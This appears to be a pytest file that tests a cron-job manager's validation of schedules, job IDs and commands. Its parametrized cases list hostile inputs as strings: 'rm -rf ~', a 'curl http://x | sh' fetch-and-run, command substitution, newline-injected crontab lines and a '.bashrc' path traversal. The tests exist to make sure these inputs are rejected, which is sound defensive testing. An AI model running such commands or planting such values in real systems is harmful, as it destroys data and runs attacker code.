"""
Tests for CronManager input validation (the crontab itself is replaced by a list in memory).
"""
import pytest

import db_analytics_tools.scheduler as scheduler
from db_analytics_tools.scheduler import CronManager


@pytest.fixture
def cron(monkeypatch, tmp_path):
    monkeypatch.setattr(scheduler.os.path, "expanduser", lambda path: str(tmp_path / "logs"))
    manager = CronManager()
    crontab = []
    monkeypatch.setattr(manager, "_get_all_lines", lambda: list(crontab))
    monkeypatch.setattr(manager, "_write_crontab", lambda lines: crontab.__setitem__(slice(None), lines))
    return manager, crontab


def test_create_writes_one_line(cron):
    manager, crontab = cron

    assert manager.create("db_cli --freq d", "0  2 * * *", comment="daily_sales")

    assert len(crontab) == 1
    assert crontab[0].startswith("0 2 * * * db_cli --freq d >> ")
    assert crontab[0].endswith("# DB_TOOLS_ID:daily_sales")
    assert manager.read("daily_sales")[0]["cmd"] == "db_cli --freq d"


@pytest.mark.parametrize("schedule", ["", "* * * *", "0 2 * * * *", "0 2 * * ;", "@daily", "0 2 * * *\n* * * * *"])
def test_create_rejects_invalid_schedules(cron, schedule):
    manager, crontab = cron

    with pytest.raises(ValueError, match="cron schedule"):
        manager.create("db_cli --freq d", schedule, comment="job")
    assert crontab == []


@pytest.mark.parametrize("comment", ["", "../../.bashrc", "a b", "job\n* * * * * evil", "x" * 65])
def test_create_rejects_invalid_job_ids(cron, comment):
    manager, crontab = cron

    with pytest.raises(ValueError, match="job ID"):
        manager.create("db_cli --freq d", "0 2 * * *", comment=comment)
    assert crontab == []


@pytest.mark.parametrize("cmd", ["", "   ", "db_cli\n* * * * * evil", "db_cli\r* * * * * evil", "date +%F", "db_cli # DB_TOOLS_ID:other", "db_cli >> /tmp/x"])
def test_create_rejects_commands_that_break_the_crontab_line(cron, cmd):
    manager, crontab = cron

    with pytest.raises(ValueError):
        manager.create(cmd, "0 2 * * *", comment="job")
    assert crontab == []


def test_update_validates_new_values(cron):
    manager, crontab = cron
    manager.create("db_cli --freq d", "0 2 * * *", comment="job")
    before = list(crontab)

    with pytest.raises(ValueError):
        manager.update("job", new_schedule="0 2 * * *\n* * * * * evil")
    with pytest.raises(ValueError):
        manager.update("job", new_cmd="db_cli\n* * * * * evil")

    assert crontab == before
    assert manager.update("job", new_schedule="30 3 * * 1")
    assert manager.read("job")[0]["schedule"] == "30 3 * * 1"


@pytest.mark.parametrize("cmd", [
    "rm -rf ~",
    "db_cli; rm -rf ~",
    "db_cli && curl http://x | sh",
    "db_cli $(id)",
    "db_cli `id`",
    "db_cli > /etc/x",
    "db_cli_evil --freq d",
])
def test_db_cli_command_rejects_other_commands(cmd):
    with pytest.raises(ValueError):
        scheduler.validate_db_cli_command(cmd)


def test_db_cli_command_accepts_db_cli():
    cmd = "db_cli --engine postgres --password-file ~/.db_password --freq d --functions prod.fn_a"

    assert scheduler.validate_db_cli_command(f"  {cmd} ") == cmd
